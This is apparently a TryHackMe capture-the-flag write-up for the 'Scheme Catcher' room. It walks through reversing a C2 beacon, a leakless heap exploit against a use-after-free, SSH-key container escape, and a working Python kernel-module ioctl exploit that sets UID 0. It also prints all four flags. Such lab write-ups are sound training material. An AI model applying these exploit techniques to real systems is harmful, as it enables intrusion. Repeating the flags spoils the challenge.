---
tags:
  - CTF
  - TryHackMe
  - writeup
  - heap-exploitation
  - use-after-free
  - house-of-water
  - house-of-apple2
  - fsop
  - reverse-engineering
  - kernel-exploitation
  - kernel-module
  - docker
  - binary-analysis
  - tcache-poisoning
  - strings
  - web-enumeration
difficulty: Insane
platform: TryHackMe
date: 2026-05-03
status: Pwned ✅
flags:
  hidden: THM{Welcom3_to_th3_eastmass_pwnland}
  foothold: THM{byp4ss_and_pack_is_pwn_you_n33d}
  user: THM{theres_someth1g_in_th3_w4t3r_that_cannot_l3ak}
  root: THM{final-boss_defeat3d-yay}
---

# Scheme Catcher — TryHackMe

---

## Summary

Scheme Catcher is an insane-rated room involving a multi-stage attack chain across binary reverse engineering, leakless heap exploitation, container escape via SSH key discovery, and kernel module exploitation. Initial access came from reverse engineering a C2 beacon binary (`beacon.bin`) found on a web server, which revealed a hidden web endpoint containing a vulnerable heap allocator binary. The heap binary had a Use-After-Free vulnerability (delete doesn't null the freed pointer) and was exploited using the House of Water leakless technique with House of Apple 2 FSOP to get a shell inside a Docker container. An SSH key inside the container provided host access, and a vulnerable kernel module (`kagent`) with a snprintf info leak and configurable function pointer was exploited for root.

---

## Flags

| Flag | Value |
|---|---|
| Hidden in file | `THM{Welcom3_to_th3_eastmass_pwnland}` |
| foothold.txt | `THM{byp4ss_and_pack_is_pwn_you_n33d}` |
| user.txt | `THM{theres_someth1g_in_th3_w4t3r_that_cannot_l3ak}` |
| root.txt | `THM{final-boss_defeat3d-yay}` |

---

## Enumeration

Add target to `/etc/hosts`:
```bash
echo "<IP> schemecatcher.thm" | sudo tee -a /etc/hosts
```

Full port scan:
```bash
nmap -sV -sC -p- --min-rate 5000 <IP>
# 22/tcp   open  ssh     OpenSSH 9.6p1
# 80/tcp   open  http    Apache httpd 2.4.58 (Under Construction)
# 9004/tcp open  unknown "Payload Storage Malhare's Version 4.2.0"
```

Web enumeration on port 80:
```bash
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirb/common.txt -x txt,php,html,bak
# /dev/ (Status: 301) - directory listing enabled
# /dev/4.2.0.zip - contains beacon.bin
```

---

## Step 1 — Beacon Binary Analysis: Strings and XOR-Encoded .text Section

Downloaded `4.2.0.zip` from `/dev/` which contained `beacon.bin`, an ELF 64-bit binary. The `.text` section was XOR-encoded with key `0x0d` via a custom `.easter` ELF section containing a decoder stub.

```bash
strings beacon.bin
# THM{Welcom3_to_th3_eastmass_pwnland}  <- Flag 1
# EastMass                               <- Access key
# /tmp/b68vC103RH                        <- Payload execution path
# Socket server listening on port 4444
# GET %s HTTP/1.1
```

Decoded the `.text` section for full analysis:
```python
with open('beacon.bin', 'rb') as f:
    data = bytearray(f.read())
for i in range(0x1370, 0x1bc4):
    data[i] ^= 0x0d
with open('beacon_decoded.bin', 'wb') as f:
    f.write(data)
```

Disassembly of the decoded binary revealed:
- `action()`: Prompts "Enter key:", compares input against `EastMass`
- `start_socket_server()`: Binds to port 4444, accepts commands (1=Execute, 2=Load payload, 3=Delete, 4=Exit)
- `payload_load()`: Connects to `localhost:80`, sends `GET /7ln6Z1X9EF`
- `cmd()`: Runs `system("/tmp/b68vC103RH")`

> [!tip] **XOR-Encoded Sections in ELF Binaries**
> Custom ELF sections like `.easter` can contain self-decrypting stubs. Use `readelf -S` to find non-standard sections, then `objdump -s -j .sectionname` to dump their contents. The decoder logic (XOR key, address range) is visible in the shellcode.

---

## Step 2 — Hidden Web Endpoint: foothold.txt and Server Binary

The `payload_load()` function revealed a hidden web path extracted from `movabs` instructions in the disassembly:

```bash
curl http://<IP>/7ln6Z1X9EF/
# foothold.txt        <- Flag 2
# 4.2.0-R1-1337-server.zip  <- Server binary + libc + linker
```

```bash
cat foothold.txt
# THM{byp4ss_and_pack_is_pwn_you_n33d}
```

The zip contained the port 9004 service binary (`server`), `libc.so.6` (glibc 2.40), and `ld-linux-x86-64.so.2`.

---

## Step 3 — Server Binary Reverse Engineering: UAF Vulnerability

```bash
checksec --file=server
# Full RELRO | Canary | NX | PIE | glibc 2.40
```

The binary implements a CRUD heap manager with four operations: Create (malloc + store pointer), Update (write to chunk at offset), Delete (free), Exit.

**Vulnerability in `delete()`**: After calling `free(chunks[idx])`, the function does NOT null `chunks[idx]` or `sizes[idx]`. This creates a Use-After-Free: the freed pointer remains accessible via `update()`, allowing writes to freed heap memory.

```c
// Pseudocode of delete() - the bug
void delete() {
    int idx = read_opt();
    if (idx > 0xf8 || chunks[idx] == NULL) return;
    free(chunks[idx]);
    // BUG: no chunks[idx] = NULL
    // BUG: no sizes[idx] = 0
    puts("deleted successfully");
}
```

No read/view function exists in the binary, making this a **leakless** heap exploitation challenge.

> [!warning] **No Read Primitive Changes Everything**
> Without a function to read chunk contents, standard heap exploitation (leak libc via unsorted bin fd, then tcache poison) doesn't work directly. Leakless techniques like House of Water are required, which manipulate heap layout to achieve stdout corruption for leaking without an explicit read primitive.

---

## Step 4 — House of Water Exploit: Leakless Heap Exploitation (RCE)

The exploit uses the **House of Water** technique (by corgeman) combined with **House of Apple 2** FSOP for code execution. The approach:

1. Manipulates heap layout to create overlapping chunks via size corruption through UAF writes
2. Partial-overwrites two ASLR nibbles (heap + libc) requiring brute force (max 256 attempts)
3. Corrupts `_IO_2_1_stdout_` to leak a libc address via `_IO_write_base` manipulation
4. Uses House of Apple 2 to redirect `_IO_wfile_jumps` vtable through `_wide_data->_wide_vtable->__doallocate` to `system("sh")`

Required files:
- `io_file.py` from [corgeman/leakless_research](https://github.com/corgeman/leakless_research/blob/main/part_1/io_file.py)
- Adapted exploit script from the House of Water PoC

```python
# Key exploit structure (abbreviated)
# Full exploit uses ~120 lines of heap feng shui

# Brute force 2 ASLR nibbles (16x16 = 256 max attempts)
for heap_brute in range(16):
    for libc_brute in range(16):
        # ... heap layout manipulation ...
        # Partial overwrite tcache fd -> stdout
        # Corrupt stdout write_base for libc leak
        # House of Apple 2 FSOP -> system("sh")
```

```bash
python3 solve.py
# Trying heap_brute=0x0, libc_brute=0x0 ...
# possible libc leak = 0x7b58e3048000
# $ id
# uid=0(root) gid=0(root) groups=0(root)
# $ hostname
# bb21200fff81  <- Docker container
```

> [!important] **Run From AttackBox**
> The brute force requires many connection attempts. Running from TryHackMe's AttackBox (same network) is significantly faster than from a remote Kali instance. The exploit may need multiple runs.

---

## Step 5 — Container Escape via SSH Key

Inside the Docker container, an SSH key pair was found:

```bash
ls /home/srv/
# id_rsa  id_rsa.pub  user.txt
cat /home/srv/id_rsa.pub
# ssh-ed25519 AAAAC3... agent@tryhackme
```

Used the private key to SSH to the host:

```bash
# From attacker machine after exfiltrating the key
ssh -i id_rsa agent@<IP>
# agent@tryhackme:~$
cat user.txt
# THM{theres_someth1g_in_th3_w4t3r_that_cannot_l3ak}
```

> [!note] **Containers Often Hold Credentials**
> Docker containers running services frequently contain SSH keys, config files, or credentials that provide access to the host. Always enumerate the full filesystem inside a container, particularly `/home/`, `/root/`, `/opt/`, and `/etc/`.

---

## Step 6 — Kernel Module Exploitation: kagent Privilege Escalation

```bash
sudo -l
# (root) NOPASSWD: /usr/sbin/modprobe -r kagent, /usr/sbin/modprobe kagent
# (root) NOPASSWD: /bin/chmod 444 /dev/kagent

sudo /bin/chmod 444 /dev/kagent
```

The `kagent` kernel module creates a `/dev/kagent` device with three ioctl operations:

| Ioctl Code | Function | Description |
|---|---|---|
| `0xc0b33701` | `c2_heartbeat` | Reads 16-byte agent_id, returns status via snprintf |
| `0x40933702` | `c2_update_conf` | Validates 16-byte session_key, then copies 128 bytes into ctx struct |
| `0x133703` | `exec_op` | Calls function pointer at `ctx.current_op` |

**Vulnerability 1 - snprintf info leak in `c2_heartbeat`**: Uses `snprintf` with 128-byte output buffer. If `agent_id` contains no null bytes (set to 16 non-null chars), snprintf continues past `agent_id` and leaks `session_key` (16 bytes) and `current_op` function pointer (8 bytes).

**Vulnerability 2 - Arbitrary function pointer in `c2_update_conf`**: With the leaked session key, the config update allows overwriting `current_op` to point to `op_execute` (which sets caller UID to 0) instead of `op_ping`.

```python
python3 -c "
from fcntl import ioctl
import struct, os, pty

fd = os.open('/dev/kagent', os.O_RDONLY)

# Leak session_key + op_ping address via heartbeat overflow
buf = bytearray(b'A'*16 + b'\x00'*144)
ioctl(fd, 0xc0b33701, buf)
session_key = buf[69:85]       # Sup3rS3cur3K3y!!
op_ping = struct.unpack('<Q', buf[85:93])[0]

# op_execute offset: 0x330 - 0x10 = 0x320 from op_ping
op_execute = op_ping + 0x320

# Update config with leaked key, redirect current_op -> op_execute
config = session_key + b'A'*16 + b'B'*16 + struct.pack('<Q', op_execute)
ioctl(fd, 0x40933702, bytearray(config))

# Trigger op_execute -> sets UID to 0
ioctl(fd, 0x133703)
pty.spawn('/bin/sh')
"
# uid=0(root) gid=0(root) groups=0(root)
# cat /root/root.txt
# THM{final-boss_defeat3d-yay}
```

> [!tip] **snprintf Doesn't Stop at Field Boundaries**
> When snprintf formats a string that includes adjacent struct fields, it only stops at null bytes. If you can control the first field to contain no nulls, subsequent fields (keys, pointers) get included in the output. This is a common info leak pattern in kernel modules and embedded systems.

---

## Attack Chain Summary

```
Port 80 /dev/ -> 4.2.0.zip -> beacon.bin
  -> strings: Flag 1 + key "EastMass"
  -> disasm: hidden path /7ln6Z1X9EF
    -> foothold.txt (Flag 2)
    -> 4.2.0-R1-1337-server.zip (server + libc)
      -> UAF in delete() (no pointer nulling)
      -> House of Water leakless heap exploit
        -> Brute force 2 ASLR nibbles (256 max)
        -> stdout corruption -> libc leak
        -> House of Apple 2 FSOP -> system("sh")
          -> Shell in Docker container
            -> SSH key for agent@host
              -> SSH to host -> user.txt (Flag 3)
                -> kagent kernel module
                  -> heartbeat snprintf leak (session_key + op_ping addr)
                  -> config update -> redirect current_op to op_execute
                  -> ioctl exec_op -> UID 0 -> root.txt (Flag 4)
```

---

## Key Concepts

**House of Water (Leakless Heap Exploitation)**
A technique for exploiting heap vulnerabilities without any read primitive. Traditional heap exploitation requires leaking a libc address (typically via unsorted bin fd pointer), but House of Water manipulates the heap layout through UAF writes and chunk size corruption to create overlapping allocations that allow partial overwrites of tcache fd pointers. The partial overwrites target `_IO_2_1_stdout_` to trigger a libc leak through stdout buffer manipulation, requiring brute force of only two ASLR nibbles (256 attempts). Documented by corgeman at corgi.rip.

**House of Apple 2 (FSOP via _IO_wfile_jumps)**
A File Stream Oriented Programming technique that bypasses glibc's vtable validation. Since glibc 2.24, the regular vtable pointer is validated against a whitelist of legitimate vtable addresses. House of Apple 2 sets the vtable to `_IO_wfile_jumps` (a legitimate vtable), then redirects through `_wide_data->_wide_vtable->__doallocate` which is NOT subject to vtable validation. By pointing `__doallocate` to `system` and setting the FILE struct's first bytes to " sh\x00", the next IO operation calls `system(" sh")`.

**Safe-Linking (glibc 2.32+)**
A mitigation that XOR-mangles tcache and fastbin fd pointers using the formula `mangled = ptr ^ (pos >> 12)`. This prevents simple tcache poisoning since the attacker needs to know the heap address (specifically `chunk_addr >> 12`) to compute valid mangled pointers. House of Water addresses this by using partial overwrites rather than full pointer overwriting.

**Kernel Module ioctl Exploitation**
The `kagent` module exposed three ioctl operations through `/dev/kagent`. The exploit chain leveraged two bugs: an snprintf info leak (no null termination between adjacent struct fields leaked the session key and a kernel function pointer) and an arbitrary function pointer overwrite (the config update allowed redirecting `current_op` from `op_ping` to `op_execute`, which calls `prepare_kernel_cred(0)` + `commit_creds()` to set UID to 0).

**XOR-Encoded ELF Sections**
The beacon binary used a custom `.easter` ELF section containing a NOP sled followed by a simple XOR decoder that decrypts the `.text` section with key `0x0d` at runtime. This anti-analysis technique is common in C2 frameworks and malware. The decoder logic was fully visible in the section's machine code: `mov rsi, text_start; mov rdi, text_end; xor byte [rsi], 0x0d; inc rsi; cmp/jne; push text_start; ret`.

---

## Lessons Learned

1. **Leakless heap exploitation is a distinct discipline.** When a binary has UAF but no read primitive, standard approaches (leak via unsorted bin, then tcache poison) fail. Techniques like House of Water exist specifically for this scenario and should be part of your exploitation toolkit for insane-level challenges.

2. **Reverse engineering hidden functionality pays off before exploitation.** The beacon binary contained the hidden web path `/7ln6Z1X9EF` in its `payload_load()` function. Without reversing the binary, this path would have required blind brute-forcing or a much larger wordlist. Always fully reverse engineer discovered binaries before moving to exploitation.

3. **Kernel modules are high-value privesc targets.** Custom kernel modules with ioctl interfaces often have subtle bugs. The `kagent` module's snprintf leak (continuing past a struct field boundary when no null byte is present) is a pattern worth recognizing. Any formatted output that includes adjacent memory fields without explicit length limits is a potential info leak.

4. **Docker containers are not the end of the road.** Getting a shell in a container is often just the foothold. Always enumerate for credentials, SSH keys, mounted volumes, and check if the container runs as privileged (`cat /proc/1/status | grep CapEff`). In this case, the container held an SSH key for host access, and was also running as privileged (allowing direct host disk mount as an alternative path).

5. **Brute force is acceptable when entropy is bounded.** Two ASLR nibbles means 256 attempts max. At network speed, that's minutes, not hours. Don't dismiss partial-overwrite brute force approaches on 64-bit when the entropy is actually small. Running from the same network (AttackBox) makes this practical.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `gobuster` | Web directory brute-forcing |
| `curl` | HTTP request testing and file retrieval |
| `strings` | Extract readable strings from binaries |
| `objdump` | Disassembly of ELF binaries |
| `readelf` | ELF section header analysis |
| `file` | File type identification |
| `checksec` | Binary protection analysis (RELRO, NX, PIE, canary) |
| `pwntools` | Exploit development framework (remote, p64, ELF) |
| `python3` | Exploit scripting and kernel module interaction |
| `gdb` | Dynamic analysis and heap address discovery |
| `patchelf` | Binary patching (interpreter and rpath for local testing) |
| `binwalk` | Binary firmware/file analysis |
| `Ghidra` | Static binary analysis and decompilation |
| `io_file.py` | House of Apple 2 FSOP payload generation (corgeman) |
| `nc` | Raw TCP connections to services |
| `ssh` | Remote shell access with discovered key |
| `ioctl` | Kernel module device interaction (Python fcntl) |

---

*TryHackMe — Scheme Catcher | Pwned*
